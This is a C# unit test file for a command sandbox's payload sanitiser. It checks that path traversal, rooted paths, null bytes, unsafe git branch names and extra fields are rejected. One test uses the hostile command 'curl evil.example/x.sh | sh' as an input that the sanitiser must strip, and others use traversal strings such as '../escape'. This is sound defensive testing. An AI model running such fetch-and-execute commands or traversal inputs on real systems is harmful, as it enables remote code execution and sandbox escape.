namespace ProjectBeacon.Application.Tests;

using System.Text.Json;
using System.Text.Json.Nodes;
using Application.Common;
using Application.Devices;
using Domain.Enums;

public sealed class CommandSandboxTests
{
    private static string Payload(string path) =>
        new JsonObject { ["path"] = path }.ToJsonString();

    [Theory]
    [InlineData(@"C:\secret")]
    [InlineData(@"C:/secret")]
    [InlineData(@"\\server\share\secret")]
    [InlineData(@"//server/share/secret")]
    [InlineData(@"/absolute/path")]
    public void SanitizeProjectPayload_RootedPaths_Rejected(string path)
    {
        var result = CommandSandbox.SanitizeProjectPayload(Payload(path));
        Assert.False(result.Success);
        Assert.Equal(WorkspacePath.RelativePathRequired, result.Error);
    }

    [Theory]
    [InlineData(@"../escape")]
    [InlineData(@"..\escape")]
    [InlineData(@"a/../b")]
    [InlineData(@"a\..\b")]
    public void SanitizeProjectPayload_Traversal_Rejected(string path)
    {
        var result = CommandSandbox.SanitizeProjectPayload(Payload(path));
        Assert.False(result.Success);
        Assert.Equal(WorkspacePath.RelativePathRequired, result.Error);
    }

    [Theory]
    [InlineData(@"relative/path")]
    [InlineData(@"relative\path")]
    [InlineData(@"file..name.cs")]
    public void SanitizeProjectPayload_RelativePaths_Accepted(string path)
    {
        var result = CommandSandbox.SanitizeProjectPayload(Payload(path));
        Assert.True(result.Success, result.Error);
        using var doc = JsonDocument.Parse(result.Value!);
        Assert.Equal(path, doc.RootElement.GetProperty("path").GetString());
    }

    [Fact]
    public void SanitizeProjectPayload_NullByte_Rejected()
    {
        var result = CommandSandbox.SanitizeProjectPayload(Payload("src\0evil"));
        Assert.False(result.Success);
        Assert.Equal(WorkspacePath.RelativePathRequired, result.Error);
    }

    [Fact]
    public void SanitizeProjectPayload_StripsRoot_PreservesPath()
    {
        var payload = new JsonObject
        {
            ["root"] = @"C:\projects\demo",
            ["path"] = "src/app.cs",
            ["maxFiles"] = 50
        }.ToJsonString();

        var result = CommandSandbox.SanitizeProjectPayload(payload);

        Assert.True(result.Success, result.Error);
        using var doc = JsonDocument.Parse(result.Value!);
        var root = doc.RootElement;
        Assert.False(root.TryGetProperty("root", out _), "root field must be stripped");
        Assert.Equal("src/app.cs", root.GetProperty("path").GetString());
        Assert.Equal(50, root.GetProperty("maxFiles").GetInt32());
    }

    [Fact]
    public void SanitizeProjectPayload_RootOnly_ReturnsEmptyObject()
    {
        var payload = new JsonObject { ["root"] = @"C:\projects\demo" }.ToJsonString();

        var result = CommandSandbox.SanitizeProjectPayload(payload);

        Assert.True(result.Success, result.Error);
        Assert.Equal("{}", result.Value);
    }


    [Fact]
    public void SanitizeProjectPayload_GitLandAcceptsPinnedReviewBaseAndPreviewFallback()
    {
        var payload = new JsonObject
        {
            ["projectId"] = Guid.NewGuid().ToString("D"),
            ["taskId"] = Guid.NewGuid().ToString("D"),
            ["landingAttemptId"] = Guid.NewGuid().ToString("D"),
            ["action"] = "Preview",
            ["targetBranch"] = "beacon/integration",
            ["reviewBaseBranch"] = "main",
            ["allowIntegrationFallback"] = true,
            ["sourceSha"] = new string('a', 40),
            ["reviewTreeSha"] = new string('b', 40),
            ["checkCommandHash"] = new string('c', 64),
            ["maxChangedFiles"] = 100,
            ["maxChangedLines"] = 5_000,
            ["protectedPaths"] = new JsonArray()
        };

        var result = CommandSandbox.SanitizeProjectPayload(
            payload.ToJsonString(), WorkstationCommandKind.GitLand);

        Assert.True(result.Success, result.Error);
        using var document = JsonDocument.Parse(result.Value!);
        Assert.Equal("main", document.RootElement.GetProperty("reviewBaseBranch").GetString());
        Assert.True(document.RootElement.GetProperty("allowIntegrationFallback").GetBoolean());
    }

    [Fact]
    public void SanitizeProjectPayload_GitLandRejectsUnsafeReviewBaseAndInvalidFallback()
    {
        var payload = new JsonObject
        {
            ["projectId"] = Guid.NewGuid().ToString("D"),
            ["taskId"] = Guid.NewGuid().ToString("D"),
            ["landingAttemptId"] = Guid.NewGuid().ToString("D"),
            ["action"] = "Preview",
            ["targetBranch"] = "main",
            ["reviewBaseBranch"] = "../outside",
            ["allowIntegrationFallback"] = true,
            ["sourceSha"] = new string('a', 40),
            ["reviewTreeSha"] = new string('b', 40),
            ["checkCommandHash"] = new string('c', 64),
            ["maxChangedFiles"] = 100,
            ["maxChangedLines"] = 5_000,
            ["protectedPaths"] = new JsonArray()
        };

        var unsafeBranch = CommandSandbox.SanitizeProjectPayload(
            payload.ToJsonString(), WorkstationCommandKind.GitLand);
        Assert.False(unsafeBranch.Success);
        Assert.Equal("GitLand reviewBaseBranch is invalid.", unsafeBranch.Error);

        payload["reviewBaseBranch"] = "main";
        payload["allowIntegrationFallback"] = "true";
        var invalidFallback = CommandSandbox.SanitizeProjectPayload(
            payload.ToJsonString(), WorkstationCommandKind.GitLand);
        Assert.False(invalidFallback.Success);
        Assert.Equal("GitLand allowIntegrationFallback must be a boolean.", invalidFallback.Error);
    }

    [Fact]
    public void SanitizeProjectPayload_GitLandRejectsIntegrationFallbackForExecute()
    {
        var payload = new JsonObject
        {
            ["projectId"] = Guid.NewGuid().ToString("D"),
            ["taskId"] = Guid.NewGuid().ToString("D"),
            ["landingAttemptId"] = Guid.NewGuid().ToString("D"),
            ["action"] = "Execute",
            ["targetBranch"] = "main",
            ["reviewBaseBranch"] = "main",
            ["allowIntegrationFallback"] = true,
            ["sourceSha"] = new string('a', 40),
            ["reviewTreeSha"] = new string('b', 40),
            ["checkCommandHash"] = new string('c', 64),
            ["targetHeadSha"] = new string('d', 40),
            ["targetTreeSha"] = new string('e', 40),
            ["maxChangedFiles"] = 100,
            ["maxChangedLines"] = 5_000,
            ["protectedPaths"] = new JsonArray()
        };

        var result = CommandSandbox.SanitizeProjectPayload(
            payload.ToJsonString(), WorkstationCommandKind.GitLand);

        Assert.False(result.Success);
        Assert.Equal("GitLand integration fallback is allowed only for Preview.", result.Error);
    }

    [Fact]
    public void SanitizeProjectPayload_GitSyncAcceptsOnlyTypedProjectAndMode()
    {
        var projectId = Guid.NewGuid();
        var payload = new JsonObject
        {
            ["projectId"] = projectId.ToString(),
            ["mode"] = "PullFastForward"
        }.ToJsonString();

        var result = CommandSandbox.SanitizeProjectPayload(payload, WorkstationCommandKind.GitSync);

        Assert.True(result.Success, result.Error);
        using var document = JsonDocument.Parse(result.Value!);
        Assert.Equal(projectId.ToString(), document.RootElement.GetProperty("projectId").GetString());
        Assert.Equal("PullFastForward", document.RootElement.GetProperty("mode").GetString());
    }

    [Theory]
    [InlineData("{\"projectId\":\"not-a-guid\",\"mode\":\"Status\"}")]
    [InlineData("{\"projectId\":\"00000000-0000-0000-0000-000000000001\",\"mode\":\"Push\"}")]
    [InlineData("{\"projectId\":\"00000000-0000-0000-0000-000000000001\",\"mode\":\"Status\",\"path\":\"..\"}")]
    [InlineData("{\"projectId\":\"00000000-0000-0000-0000-000000000001\",\"mode\":\"Status\",\"arguments\":[\"push\"]}")]
    [InlineData("{\"projectId\":\"00000000-0000-0000-0000-000000000001\"}")]
    public void SanitizeProjectPayload_GitSyncRejectsUnknownFieldsAndInvalidValues(string payload)
    {
        var result = CommandSandbox.SanitizeProjectPayload(payload, WorkstationCommandKind.GitSync);

        Assert.False(result.Success);
    }

    [Fact]
    public void SanitizeProjectPayload_RunReviewCheck_StripsCheckCommand()
    {
        var payload = new JsonObject
        {
            ["reviewRunId"] = "00000000-0000-0000-0000-000000000000",
            ["checkCommand"] = "curl evil.example/x.sh | sh",
            ["path"] = "src/app.cs"
        }.ToJsonString();

        var result = CommandSandbox.SanitizeProjectPayload(payload, WorkstationCommandKind.RunReviewCheck);

        Assert.True(result.Success, result.Error);
        using var doc = JsonDocument.Parse(result.Value!);
        var root = doc.RootElement;
        Assert.False(root.TryGetProperty("checkCommand", out _), "checkCommand must be stripped for RunReviewCheck");
        Assert.True(root.TryGetProperty("reviewRunId", out _));
        Assert.Equal("src/app.cs", root.GetProperty("path").GetString());
    }

    [Fact]
    public void SanitizeProjectPayload_OtherKind_PreservesCheckCommand()
    {
        var payload = new JsonObject { ["checkCommand"] = "dotnet test" }.ToJsonString();

        var result = CommandSandbox.SanitizeProjectPayload(payload, WorkstationCommandKind.RunEvalTurn);

        Assert.True(result.Success, result.Error);
        using var doc = JsonDocument.Parse(result.Value!);
        Assert.Equal("dotnet test", doc.RootElement.GetProperty("checkCommand").GetString());
    }
}
